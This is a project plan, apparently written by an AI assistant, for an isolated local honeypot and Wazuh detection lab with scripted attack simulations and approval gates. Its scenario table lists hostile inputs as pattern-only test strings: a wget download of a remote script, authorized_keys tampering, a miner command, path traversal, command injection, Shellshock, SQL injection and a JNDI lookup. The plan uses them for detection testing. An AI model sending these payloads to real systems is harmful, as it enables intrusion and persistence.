# Phase 0 — Plan: internet-honeypot-soc (local VirtualBox build)

Status: Historical Phase 0 plan, kept as written. Approved and built. The current state is in docs/FINAL_REPORT.md.
Date: 2026-12-24. Replaces the earlier cloud plan; there is no cloud component and no cost.

## 1. Host facts (read-only check, 2026-12-24)

| Item | Value |
|---|---|
| VirtualBox | 7.1.4r165100 |
| Existing VMs (**will not be touched**) | soc-siem01, corp-lnx01, corp-ws01 |
| Existing internal networks (**will not be used**) | `intnet`, `soclab-lan` |
| Host-only adapter | 192.168.56.1 (**will not be used**) |
| Host RAM / CPU threads | 31.4 GB / 16 |
| Free disk | C: 118 GB, D: 55 GB, F: 432 GB |

## 2. VM list

Every VM name starts with `hpsoc-`. The build scripts refuse to act on any VM without that prefix, so the first lab's VMs cannot be touched by mistake.

| VM | Role | vCPU | RAM | Disk | IP on `hpsoc-isolated` |
|---|---|---|---|---|---|
| `hpsoc-template` | Ubuntu Server 24.04 base image + offline package cache. Never joins the isolated network; never runs honeypot services. Powered off after build. | 2 | 2 GB | 25 GB | — |
| `hpsoc-wazuh` | Wazuh manager (manager only, no indexer/dashboard), custom decoders/rules, `responder.py`, `metrics.py` | 2 | 4 GB | linked clone | 10.66.10.10 |
| `hpsoc-honeypot` | Cowrie (SSH 22 / Telnet 23 via nftables redirect), HTTP honeypot (80), Wazuh agent, nftables | 1 | 1.5 GB | linked clone | 10.66.10.20 |
| `hpsoc-attacker` | Runs this project's attack-simulation scripts only | 1 | 1 GB | linked clone | 10.66.10.50 (+ aliases .101–.120) |

Peak RAM with all three clones running is about 6.5 GB. Linked clones keep the disk footprint to roughly 30–35 GB in total.
VM storage location is outside the project folder. See decision D5.

## 3. Network layout

```
  ┌──────────── VirtualBox internal network "hpsoc-isolated" (10.66.10.0/24) ────────────┐
  │   no DHCP, no gateway, no DNS, no NAT, no bridge, no host-only adapter                │
  │                                                                                        │
  │  hpsoc-attacker 10.66.10.50        hpsoc-honeypot 10.66.10.20     hpsoc-wazuh 10.66.10.10
  │  (+ .101–.120 simulated           Cowrie :2222/:2223            wazuh-manager
  │     attacker identities)  ───▶    HTTP pot :8080           ───▶ 1514/1515 (agent, AES/TLS)
  │                       22/23/80    nft redirect 22/23/80          responder.py, metrics.py
  │                                   wazuh-agent  ◀── active response (same agent channel)
  └────────────────────────────────────────────────────────────────────────────────────────┘
        Host ⇄ VM only through VBoxManage guestcontrol (file copy / run), no network path.
```

- **Each clone has exactly one NIC**, set to `intnet` mode with the name `hpsoc-isolated`. NICs 2–8 are `none`. Shared folders: none. Clipboard and drag-and-drop: disabled. VRDE: off.
- Static IPs via netplan, with **no default route**. The subnet `10.66.10.0/24` does not overlap the first lab (10.10.20.0/24) or the host-only network (192.168.56.0/24).
- **Honeypot egress** uses nftables `output policy drop`. It allows only loopback, established traffic, and tcp 1514/1515 to 10.66.10.10. Cowrie's emulated `wget` therefore fails, by design.
- **Isolation check script** (`infra/verify_isolation.ps1` plus an in-guest `verify_isolation.sh`). Its output is saved under `runs/` as evidence before any attack run.
  - Host side: `showvminfo` must show one NIC, on `hpsoc-isolated`, and no shared folders.
  - Guest side: no default route. Connections to 1.1.1.1, 10.10.20.5 and 192.168.56.1 must all fail.

## 4. How software gets in without internet — needs your decision (D1)

The isolated VMs have no internet, but Ubuntu packages, the Wazuh packages and Cowrie's Python wheels must come from somewhere.

**Recommended: template with temporary NAT, clones always isolated.**
1. `hpsoc-template` gets one **temporary NAT adapter**. Note that a NAT adapter can reach anything your host can reach, including your home LAN. This is the only VM that ever has one.
2. On the template: install Ubuntu and the base packages, and **download only** (not install) `wazuh-manager`, `wazuh-agent`, `python3-paramiko`, and the Cowrie wheels into `/opt/hpsoc-offline/`.
3. Remove the NAT adapter (`--nic1 none`), take a snapshot, and power off.
4. Create the three linked clones from that snapshot, each attached only to `hpsoc-isolated`. Each clone installs its packages from the local cache. Every clone gets a new machine-id, hostname and SSH host keys.

The honeypot, manager and attacker VMs therefore never have a NAT or bridged adapter.

*Alternative:* build the offline cache some other way and pass it in as an ISO. This takes more time and needs a Linux machine to resolve the dependencies.

## 5. Install list (each install needs your approval at the time)

| Where | Software | Source |
|---|---|---|
| Host, **project folder only** | `.venv` with `pytest`, `ruff`, `pycdlib` (only if ISO transfer is chosen) | PyPI (decision D3) |
| `hpsoc-template` | Ubuntu Server 24.04 (from your ISO), `openssh-server`, `nftables`, `python3-venv`, `jq`, VirtualBox Guest Additions (from the host's own `VBoxGuestAdditions.iso`, needs `build-essential` and kernel headers) | Ubuntu archive, VirtualBox install |
| `hpsoc-template` (download-only cache) | `wazuh-manager`, `wazuh-agent` (version pinned and recorded at download time), `python3-paramiko`, Cowrie + dependency wheels | packages.wazuh.com, Ubuntu archive, PyPI |
| `hpsoc-wazuh` | wazuh-manager, this project's decoders/rules, active-response config, `responder.py`, `metrics.py` (stdlib only) | local cache + project ISO/copy |
| `hpsoc-honeypot` | Cowrie in a venv (unprivileged `cowrie` user), HTTP honeypot (Python stdlib, unprivileged), wazuh-agent, nftables rules, `nft-block.sh` active-response script | local cache + project |
| `hpsoc-attacker` | python3-paramiko, this project's `attacksim/` scripts | local cache + project |

**Moving files between host and VMs (D4):** recommended is `VBoxManage guestcontrol copyto/copyfrom` (needs Guest Additions, no network path). Results come back to `runs/` on the host the same way.

## 6. Data-generation approach

- **Starting point:** `data/` and `runs/` start empty, containing only `.gitkeep`. No existing datasets, logs, fixtures or captures are used. Everything under `runs/` is produced by this build's own attack runs.
- **Attack scripts (`attacksim/`):** Python, run only on `hpsoc-attacker`.
  - **Target guard:** before every connection, the target must be exactly the honeypot IP and must be inside 10.66.10.0/24. Anything else aborts the run.
  - **Rate limit:** traffic is rate-limited.
  - **Manifest:** every step is written to a run manifest (`runs/<run-id>/manifest.jsonl`) with the step, source IP, expected rule ID and timestamps.
- **Simulated attackers:** the attacker VM adds IP aliases .101–.120, and each scenario binds to its own source IP. This gives multiple attacker identities, clearly labelled as simulated.
- **Scenarios** (all benign; "pattern only" means only the text string is sent, with nothing working behind it):

| Scenario | What it sends | Target rules |
|---|---|---|
| ssh_bruteforce | 10 wrong passwords for `root` in < 60 s, SSH | 100100, 100101 |
| telnet_bruteforce | same over Telnet (own minimal socket client) | 100100, 100101 |
| password_spray | 12 usernames × 1 password | 100102 |
| fake_account_login | correct creds for a fake Cowrie account (from generated `userdb.txt`), after a brute force | 100103, 100104 |
| post_login_commands | `uname -a`, `cat /proc/cpuinfo`, `wget http://10.66.10.99/x.sh` (host does not exist), `echo <fake key> >> ~/.ssh/authorized_keys`, crontab line, `history -c`, `./xmrig -o stratum+tcp://pool.invalid:3333` (**pattern only**, no miner exists) | 100105–100111 |
| conn_scan_burst | TCP connect to the honeypot's ports 1–1024 at ≤ 200/s | 100120 (nftables log) |
| web_probe | fake admin login POSTs, `/.env`, `/.git/config`, `../../etc/passwd`, `;id`, Shellshock header, `' OR 1=1--`, `${jndi:ldap://10.66.10.99/a}` (**pattern only**, nothing is listening and the honeypot is not Java), scanner-style User-Agent | 100200–100208 |
| allowlist_check | probes from an allow-listed alias | verifies the responder does **not** block |

- **Validation:** `tools/validate_run.py` joins the manifest with the copied-back `alerts.json`. A rule is marked **VALIDATED** only if an alert with that rule ID, from the expected source IP, appears within the step's time window in a recorded run. Otherwise it is **NOT TESTED**. The catalog status column is generated from this, not written by hand.
- **Unit tests** on the host use small inputs generated during this build, by the scripts or by the tests themselves. Their results are never counted as VALIDATED.
- **Countries/ASNs:** every IP is private, so the live report will honestly show `private (lab)`. The GeoIP code path is unit-tested with a mocked lookup and labelled NOT TESTED against a real database.

## 7. Detections (planned, final set fixed in Phase 3)

| ID | Detection | ATT&CK |
|---|---|---|
| 100100 | Cowrie login failed (base) | T1110.001 |
| 100101 | SSH/Telnet brute force (≥ 8 fails / 60 s, same IP) | T1110.001 |
| 100102 | Password spraying (≥ 8 usernames / 120 s, same IP) | T1110.003 |
| 100103 | Successful honeypot login | T1078 |
| 100104 | Successful login after brute force | T1110.001, T1078 |
| 100105 | Command in session (base) | T1059.004 |
| 100106 | Tool download (wget/curl/tftp) | T1105 |
| 100107 | System discovery | T1082 |
| 100108 | authorized_keys tampering | T1098.004 |
| 100109 | Cron persistence | T1053.003 |
| 100110 | History clearing | T1070.003 |
| 100111 | Cryptominer indicators | T1496 |
| 100120 | Connection-scan burst (nftables log) | T1046 |
| 100200 | HTTP request (base) | — |
| 100201 | Fake admin login attempt | T1110.001 |
| 100202 | Admin login brute force | T1110.001 |
| 100203 | Path traversal / LFI | T1190 |
| 100204 | Secret-file probing | T1595.003 |
| 100205 | Command injection / Shellshock | T1190 |
| 100206 | SQL injection pattern | T1190 |
| 100207 | Exploit-path / Log4Shell-style string | T1190 |
| 100208 | Scanner User-Agent | T1595.002 |

## 8. Response automation (unchanged design, now local)

`responder.py` runs on the manager and reads alerts at level ≥ 10.
- **Allow-list:** the manager, the honeypot, `MGMT_IP` from `.env`, plus the designated allow-list alias. Allow-listed IPs are never blocked.
- **Enrichment:** an optional threat-intel API key exists, but there is no internet in this lab, so enrichment is disabled, unit-tested with a mock, and NOT TESTED live.
- **Dry-run by default.** Every decision goes to a JSONL audit log.
- **`--apply`:** sends a Wazuh active-response command to the agent. On the honeypot, `nft-block.sh` re-checks the allow-list and adds the IP to an nftables set with a timeout.

## 9. Phases, gates and time estimates

The time estimates are rough. "Elapsed" includes VM install and boot time. ⛔ marks a gate where I stop and wait for you.

| Phase | Work | My build time | Elapsed incl. VMs | Needs your approval for |
|---|---|---|---|---|
| 0 | This plan | done | — | ⛔ approve the plan and decisions D1–D5 |
| 1 | Repo scaffold, README (AI disclosure), `.gitignore`, `.env.example`, LICENSE placeholder, empty `data/` and `runs/`, pytest + ruff config, scaffold tests | 20–30 min | — | ⛔ phase gate |
| 2 | VM build scripts (VBoxManage, name-prefix guard), netplan/nftables configs, offline-cache script, isolation-verify scripts, static tests. **Generated, not run.** | 1.5–2 h | — | ⛔ phase gate |
| 2b | Execute: create template → install Ubuntu → build offline cache → remove NAT → clone ×3 → isolation evidence | — | 1.5–2.5 h | ⛔ each VM creation/change and each install |
| 3 | Cowrie + HTTP honeypot config, decoders, rules, catalog, `attacksim/`, `validate_run.py`, unit tests; then deploy into VMs, run recorded attacks, real `wazuh-logtest`, fix and re-run | 3–4 h | +1.5–2 h | ⛔ installs into VMs, each attack run, phase gate |
| 4 | `responder.py`, `nft-block.sh`, pytest (dry-run, allow-list, expiry, audit); live dry-run on recorded alerts; optional live `--apply` run | 2–2.5 h | +30–45 min | ⛔ live `--apply`, phase gate |
| 5 | `metrics.py` + tests on generated data; report from recorded runs | 1–1.5 h | +15 min | ⛔ phase gate |
| 6 | Runbook (rebuild from zero, teardown), final report | 1 h | — | ⛔ final review, commit only when you say so |

**Total: about 9–12 h of build work plus 4–6 h of VM time, in practice 2–3 sessions.**

## 10. Decisions needed before Phase 1

| ID | Decision | Recommendation |
|---|---|---|
| D1 | How software reaches the isolated VMs | Template VM with temporary NAT, removed before cloning (§4) |
| D2 | Ubuntu Server 24.04 ISO | You give the path to an ISO you already have, or say where it may be downloaded (outside the project folder) |
| D3 | Host test tooling | `.venv` inside the project folder with pytest + ruff from PyPI; test on Python 3.14 and label it as such |
| D4 | Host ⇄ VM file transfer | Guest Additions + `VBoxManage guestcontrol` (no network path) |
| D5 | VM storage folder | `<VM_ROOT>\hpsoc\` (most free space, separate from the first lab) |

## 11. Known limits (stated up front)

- Python: only 3.14.4 is installed on the host. Code will target 3.12 (ruff `target-version = "py312"`). Host tests run on 3.14 unless you install 3.12. The VMs run Ubuntu 24.04's own Python 3.12, so scripts that run in the VMs are tested on 3.12 there.
- Docker is not needed now, because `wazuh-logtest` runs on the real `hpsoc-wazuh` VM.
- Ubuntu automated install (`VBoxManage unattended install`) with 24.04 is NOT TESTED. The fallback is a manual install following a runbook (about 20 min).
- There is no internet in the lab, so live threat-intel enrichment and GeoIP cannot be tested.
- The simulated attackers are this project's own scripts, not real internet traffic. The metrics describe the simulation, not real-world attacker behaviour.
